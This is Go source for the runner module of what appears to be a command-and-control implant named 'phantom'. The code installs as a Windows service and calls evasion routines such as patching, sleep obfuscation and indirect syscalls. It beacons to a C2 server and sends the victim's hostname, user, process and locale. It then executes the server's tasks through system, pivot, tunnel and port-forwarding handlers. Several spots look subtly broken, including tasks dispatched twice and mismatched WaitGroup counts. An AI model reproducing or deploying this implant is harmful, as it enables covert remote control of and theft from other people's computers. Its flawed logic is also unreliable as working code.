package runner


import (
	"errors"

	insecureRand "math/rand"
	"os"
	"os/user"
	"runtime"
	"time"

	"sync"

	"log"

	consts "github.com/cryptdefender3232/phantom/implant/phantom/constants"
	"github.com/cryptdefender3232/phantom/implant/phantom/evasion"
	"github.com/cryptdefender3232/phantom/implant/phantom/handlers"
	"github.com/cryptdefender3232/phantom/implant/phantom/hostuuid"
	"github.com/cryptdefender3232/phantom/implant/phantom/limits"
	"github.com/cryptdefender3232/phantom/implant/phantom/locale"
	"github.com/cryptdefender3232/phantom/implant/phantom/pivots"
	"github.com/cryptdefender3232/phantom/implant/phantom/transports"
	"github.com/cryptdefender3232/phantom/implant/phantom/version"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"

	"github.com/gofrs/uuid"
	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/reflect/protoreflect"

	"golang.org/x/sys/windows/svc"
)

var (
	InstanceID       string
	connectionErrors = 0
	ErrTerminate     = errors.New("terminate")
)

func init() {
	id, err := uuid.NewV4()
	if err != nil {
		buf := make([]byte, 16)
		insecureRand.Read(buf)
		id = uuid.FromBytesOrNil(buf)
	}
	InstanceID = id.String()
}


type phantomService struct{}

func (serv *phantomService) Execute(args []string, r <-chan svc.ChangeRequest, changes chan<- svc.Status) (ssec bool, errno uint32) {
	const cmdsAccepted = svc.AcceptStop | svc.AcceptShutdown | svc.AcceptPauseAndContinue
	changes <- svc.Status{State: svc.Running, Accepts: cmdsAccepted}
	for {
		select {
		default:
			beaconStartup()
			sessionStartup()
		case c := <-r:
			switch c.Cmd {
			case svc.Interrogate:
				changes <- c.CurrentStatus
			case svc.Stop, svc.Shutdown:
				changes <- svc.Status{State: svc.Stopped, Accepts: cmdsAccepted}
			case svc.Pause:
				changes <- svc.Status{State: svc.Paused, Accepts: cmdsAccepted}
			case svc.Continue:
				changes <- svc.Status{State: svc.Running, Accepts: cmdsAccepted}
			default:
			}
		}
	}
}


func Main() {

	log.SetFlags(log.LstdFlags | log.Lshortfile)
	debugFilePath := "{{ .Config.DebugFile }}"
	if debugFilePath != "" {
		file, err := os.OpenFile(debugFilePath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0666)
		if err == nil {
			log.SetOutput(file)
		}
	}

	log.Printf("Hello my name is %s", consts.PhantomName)

	limits.ExecLimits()

	evasion.PatchAll()
	evasion.EnableSleepObfuscation()
	evasion.InitIndirectSyscalls()

	svc.Run("", &phantomService{})

	beaconStartup()
	sessionStartup()

}

func beaconStartup() {
	log.Printf("Running in Beacon mode with ID: %s", InstanceID)
	abort := make(chan struct{})
	defer func() {
		abort <- struct{}{}
	}()
	beacons := transports.StartBeaconLoop(abort)
	for beacon := range beacons {
		log.Printf("Next beacon = %v", beacon)
		if beacon != nil {
			if c2 := transports.GetC2URI(); c2 != "" && c2 != beacon.ActiveC2 {
				log.Printf("[beacon] skipping stale beacon for %s, c2-uri is %s", beacon.ActiveC2, c2)
				continue
			}
			err := beaconMainLoop(beacon)
			if err != nil {
				connectionErrors++
				if transports.GetMaxConnectionErrors() < connectionErrors {
					return
				}
			}
		}
		if c2 := transports.GetC2URI(); c2 != "" && (beacon == nil || c2 != beacon.ActiveC2) {
			continue
		}
		reconnect := transports.GetReconnectInterval()
		log.Printf("Reconnect sleep: %s", reconnect)
		evasion.ObfuscatedSleep(uint32(reconnect.Milliseconds()))
		time.Sleep(reconnect)
	}
}


func sessionStartup() {
	log.Printf("Running in session mode")
	abort := make(chan struct{})
	defer func() {
		abort <- struct{}{}
	}()
	connections := transports.StartConnectionLoop(abort)
	for connection := range connections {
		if connection != nil {
			err := sessionMainLoop(connection)
			if err != nil {
				if err == ErrTerminate {
					connection.Cleanup()
					return
				}
				connectionErrors++
				if transports.GetMaxConnectionErrors() < connectionErrors {
					return
				}
			}
		}
		reconnect := transports.GetReconnectInterval()
		log.Printf("Reconnect sleep: %s", reconnect)
		evasion.ObfuscatedSleep(uint32(reconnect.Milliseconds()))
		time.Sleep(reconnect)
	}
}


func beaconMainLoop(beacon *transports.Beacon) error {
	err := beacon.Init()
	if err != nil {
		log.Printf("Beacon init error: %s", err)
		return err
	}
	defer func() {
		err := beacon.Cleanup()
		if err != nil {
			log.Printf("[beacon] cleanup failure %s", err)
		}
	}()

	err = beacon.Start()
	if err != nil {
		log.Printf("Error starting beacon: %s", err)
		connectionErrors++
		if transports.GetMaxConnectionErrors() < connectionErrors {
			return err
		}
		return nil
	}
	connectionErrors = 0
	log.Printf("Registering beacon with server")
	nextCheckin := time.Now().Add(beacon.Duration())
	register := registerPhantom()
	register.ActiveC2 = beacon.ActiveC2
	register.ProxyURL = beacon.ProxyURL
	beacon.Send(wrapEnvelope(phantompb.MsgBeaconRegister, &phantompb.BeaconRegister{
		ID:          InstanceID,
		Interval:    beacon.Interval(),
		Jitter:      beacon.Jitter(),
		Register:    register,
		NextCheckin: int64(beacon.Duration().Seconds()),
	}))
	time.Sleep(time.Second)
	beacon.Close()

	pendingResults := make(chan *phantompb.Envelope, 100)
	errors := make(chan error)
	shortCircuit := make(chan struct{})

	for {
		duration := beacon.Duration()
		nextCheckin = time.Now().Add(duration)

		go func() {
			oldInterval := beacon.Interval()
			err := beaconMain(beacon, nextCheckin, pendingResults)
			if err != nil {
				log.Printf("[beacon] main error: %v", nextCheckin)
				errors <- err
			} else if oldInterval != beacon.Interval() {
				shortCircuit <- struct{}{}
			}
		}()

		log.Printf("[beacon] sleep until %v", nextCheckin)
		select {
		case <-errors:
			return err
		case <-time.After(duration):
		case <-shortCircuit:
		}

		if c2 := transports.GetC2URI(); c2 != "" && c2 != beacon.ActiveC2 {
			log.Printf("[beacon] C2 URI changed to %s, reconnecting...", c2)
			return nil
		}
	}
	return nil
}

func beaconMain(beacon *transports.Beacon, nextCheckin time.Time, pendingResults chan *phantompb.Envelope) error {
	err := beacon.Start()
	if err != nil {
		log.Printf("[beacon] start failure %s", err)
		return err
	}
	defer func() {
		log.Printf("[beacon] closing ...")
		time.Sleep(time.Second)
		beacon.Close()
	}()

	var completedResults []*phantompb.Envelope
collecting:
	for {
		select {
		case result := <-pendingResults:
			completedResults = append(completedResults, result)
		default:
			break collecting
		}
	}

	log.Printf("[beacon] sending check in with %d pending results...", len(completedResults))
	err = beacon.Send(wrapEnvelope(phantompb.MsgBeaconTasks, &phantompb.BeaconTasks{
		ID:          InstanceID,
		NextCheckin: int64(beacon.Duration().Seconds()),
		Tasks:       completedResults,
	}))
	if err != nil {
		log.Printf("[beacon] send failure %s", err)
		return err
	}
	log.Printf("[beacon] recv task(s) ...")
	envelope, err := beacon.Recv()
	if err != nil {
		log.Printf("[beacon] recv failure %s", err)
		return err
	}
	if envelope == nil {
		log.Printf("[beacon] read nil envelope (no tasks)")
		return nil
	}
	tasks := &phantompb.BeaconTasks{}
	err = proto.Unmarshal(envelope.Data, tasks)
	if err != nil {
		log.Printf("[beacon] unmarshal failure %s", err)
		return err
	}

	log.Printf("[beacon] received %d task(s) from server", len(tasks.Tasks))
	if len(tasks.Tasks) == 0 {
		return nil
	}

	var tasksExtensionRegister []*phantompb.Envelope
	var tasksOther []*phantompb.Envelope

	for _, task := range tasks.Tasks {
		switch task.Type {
		case phantompb.MsgRegisterExtensionReq:
			tasksExtensionRegister = append(tasksExtensionRegister, task)
		default:
			tasksOther = append(tasksOther, task)
		}
	}

	for _, r := range beaconHandleTasklist(tasksExtensionRegister) {
		pendingResults <- r
	}

	beaconDispatchTasks(tasksOther, pendingResults)

	log.Printf("[beacon] tasks dispatched to background, check-in complete")
	return nil
}

func beaconDispatchTasks(tasks []*phantompb.Envelope, pendingResults chan *phantompb.Envelope) {
	sysHandlers := handlers.GetSystemHandlers()
	specHandlers := handlers.GetKillHandlers()

	for _, task := range tasks {
		log.Printf("[beacon] dispatching task %d", task.Type)
		if handler, ok := sysHandlers[task.Type]; ok {
			data := task.Data
			taskID := task.ID
			go func() {
				handlers.WrapperHandler(handler, data, func(data []byte, err error) {
					if err != nil {
						log.Printf("[beacon] handler function returned an error: %s", err)
					}
					log.Printf("[beacon] task completed (id: %d)", taskID)
					pendingResults <- &phantompb.Envelope{
						ID:   taskID,
						Data: data,
					}
				})
			}()
			go func() {
				handler(data, func(data []byte, err error) {
					if err != nil {
						log.Printf("[beacon] handler function returned an error: %s", err)
					}
					log.Printf("[beacon] task completed (id: %d)", taskID)
					pendingResults <- &phantompb.Envelope{
						ID:   taskID,
						Data: data,
					}
				})
			}()
		} else if task.Type == phantompb.MsgOpenSession {
			go openSessionHandler(task.Data)
			pendingResults <- &phantompb.Envelope{
				ID:   task.ID,
				Data: []byte{},
			}
		} else if handler, ok := specHandlers[task.Type]; ok {
			go handler(task.Data, nil)
		} else {
			pendingResults <- &phantompb.Envelope{
				ID:                 task.ID,
				UnknownMessageType: true,
			}
		}
	}
}

func beaconHandleTasklist(tasks []*phantompb.Envelope) []*phantompb.Envelope {
	results := []*phantompb.Envelope{}
	resultsMutex := &sync.Mutex{}
	wg := &sync.WaitGroup{}
	sysHandlers := handlers.GetSystemHandlers()
	specHandlers := handlers.GetKillHandlers()

	for _, task := range tasks {
		log.Printf("[beacon] execute task %d", task.Type)
		if handler, ok := sysHandlers[task.Type]; ok {
			wg.Add(1)
			data := task.Data
			taskID := task.ID
			go func() {
				defer wg.Done()
				handlers.WrapperHandler(handler, data, func(data []byte, err error) {
					resultsMutex.Lock()
					defer resultsMutex.Unlock()
					if err != nil {
						log.Printf("[beacon] handler function returned an error: %s", err)
					}
					log.Printf("[beacon] task completed (id: %d)", taskID)
					results = append(results, &phantompb.Envelope{
						ID:   taskID,
						Data: data,
					})
				})
			}()
			go func() {
				defer wg.Done()
				handler(data, func(data []byte, err error) {
					resultsMutex.Lock()
					defer resultsMutex.Unlock()
					if err != nil {
						log.Printf("[beacon] handler function returned an error: %s", err)
					}
					log.Printf("[beacon] task completed (id: %d)", taskID)
					results = append(results, &phantompb.Envelope{
						ID:   taskID,
						Data: data,
					})
				})
			}()
		} else if task.Type == phantompb.MsgOpenSession {
			go openSessionHandler(task.Data)
			resultsMutex.Lock()
			results = append(results, &phantompb.Envelope{
				ID:   task.ID,
				Data: []byte{},
			})
			resultsMutex.Unlock()
		} else if handler, ok := specHandlers[task.Type]; ok {
			wg.Add(1)
			handler(task.Data, nil)
		} else {
			resultsMutex.Lock()
			results = append(results, &phantompb.Envelope{
				ID:                 task.ID,
				UnknownMessageType: true,
			})
			resultsMutex.Unlock()
		}
	}

	log.Printf("[beacon] waiting for task(s) to complete ...")
	wg.Wait()
	log.Printf("[beacon] all tasks completed, sending results to server")

	return results
}

func openSessionHandler(data []byte) {
	openSession := &phantompb.OpenSession{}
	err := proto.Unmarshal(data, openSession)
	if err != nil {
		log.Printf("[beacon] failed to parse open session msg: %s", err)
	}

	if openSession.Delay != 0 {
		log.Printf("[beacon] delay %s", time.Duration(openSession.Delay))
		time.Sleep(time.Duration(openSession.Delay))
	}

	go func() {
		abort := make(chan struct{})
		connections := transports.StartConnectionLoop(abort, openSession.C2S...)
		defer func() { abort <- struct{}{} }()
		connectionAttempts := 0
		for connection := range connections {
			connectionAttempts++
			if connection != nil {
				err := sessionMainLoop(connection)
				if err == ErrTerminate {
					connection.Cleanup()
					return
				}
				if err == nil {
					break
				}
				log.Printf("[beacon] failed to connect to server: %s", err)
			}
			if len(openSession.C2S) <= connectionAttempts {
				log.Printf("[beacon] failed to connect to server, max connection attempts reached")
				break
			}
		}
	}()
}


func sessionMainLoop(connection *transports.Connection) error {
	if connection == nil {
		log.Printf("[session] nil connection!")
		return nil
	}
	err := connection.Start()
	if err != nil {
		log.Printf("[session] failed to establish connection: %s", err)
		return err
	}
	pivots.RestartAllListeners(connection.Send)
	defer pivots.StopAllListeners()
	defer connection.Stop()

	connectionErrors = 0
	register := registerPhantom()
	register.ActiveC2 = connection.URL()
	register.ProxyURL = connection.ProxyURL()
	connection.Send <- wrapEnvelope(phantompb.MsgRegister, register)

	pivotHandlers := handlers.GetPivotHandlers()
	tunHandlers := handlers.GetTunnelHandlers()
	sysHandlers := handlers.GetSystemHandlers()
	specialHandlers := handlers.GetKillHandlers()
	rportfwdHandlers := handlers.GetRportFwdHandlers()

	for envelope := range connection.Recv {
		envelope := envelope
		if _, ok := specialHandlers[envelope.Type]; ok {
			log.Printf("[recv] specialHandler %d", envelope.Type)
			return ErrTerminate
		} else if handler, ok := pivotHandlers[envelope.Type]; ok {
			log.Printf("[recv] pivotHandler with type %d", envelope.Type)
			go handler(envelope, connection)
		} else if handler, ok := rportfwdHandlers[envelope.Type]; ok {
			log.Printf("[recv] rportfwdHandler with type %d", envelope.Type)
			go handler(envelope, connection)
		} else if handler, ok := sysHandlers[envelope.Type]; ok {

			log.Printf("[recv] sysHandler %d", envelope.Type)

			go handlers.WrapperHandler(handler, envelope.Data, func(data []byte, err error) {
				if err != nil {
					log.Printf("[session] handler function returned an error: %s", err)
				}
				connection.Send <- &phantompb.Envelope{
					ID:   envelope.ID,
					Data: data,
				}
			})
			go handler(envelope.Data, func(data []byte, err error) {
				if err != nil {
					log.Printf("[session] handler function returned an error: %s", err)
				}
				connection.Send <- &phantompb.Envelope{
					ID:   envelope.ID,
					Data: data,
				}
			})
		} else if handler, ok := tunHandlers[envelope.Type]; ok {
			log.Printf("[recv] tunHandler %d", envelope.Type)
			go handler(envelope, connection)
		} else if envelope.Type == phantompb.MsgCloseSession {
			return nil
		} else {
			log.Printf("[recv] unknown envelope type %d", envelope.Type)
			connection.Send <- &phantompb.Envelope{
				ID:                 envelope.ID,
				Data:               nil,
				UnknownMessageType: true,
			}
		}
	}
	return nil
}

func wrapEnvelope(msgType uint32, message protoreflect.ProtoMessage) *phantompb.Envelope {
	data, err := proto.Marshal(message)
	if err != nil {
		log.Printf("Failed to encode register msg %s", err)
		return nil
	}
	return &phantompb.Envelope{
		Type: msgType,
		Data: data,
	}
}

func registerPhantom() *phantompb.Register {
	hostname, err := os.Hostname()
	if err != nil {
		log.Printf("Failed to determine hostname %s", err)
		hostname = ""
	}
	currentUser, err := user.Current()
	if err != nil {

		log.Printf("Failed to determine current user %s", err)

		currentUser = &user.User{
			Username: "<err>",
			Uid:      "<err>",
			Gid:      "<err>",
		}

	}
	filename, err := os.Executable()
	if err != nil {
		if 0 < len(os.Args) {
			filename = os.Args[0]
		} else {
			filename = "<err>"
		}
	}

	uuid := hostuuid.GetUUID()
	log.Printf("Host Uuid: %s", uuid)

	return &phantompb.Register{
		Name:              consts.PhantomName,
		Hostname:          hostname,
		Uuid:              uuid,
		Username:          currentUser.Username,
		Uid:               currentUser.Uid,
		Gid:               currentUser.Gid,
		Os:                runtime.GOOS,
		Version:           version.GetVersion(),
		Arch:              runtime.GOARCH,
		Pid:               int32(os.Getpid()),
		Filename:          filename,
		ReconnectInterval: int64(transports.GetReconnectInterval()),
		ConfigID:          "{{ .Config.ID }}",
		PeerID:            pivots.MyPeerID,
		Locale:            locale.GetLocale(),
	}
}
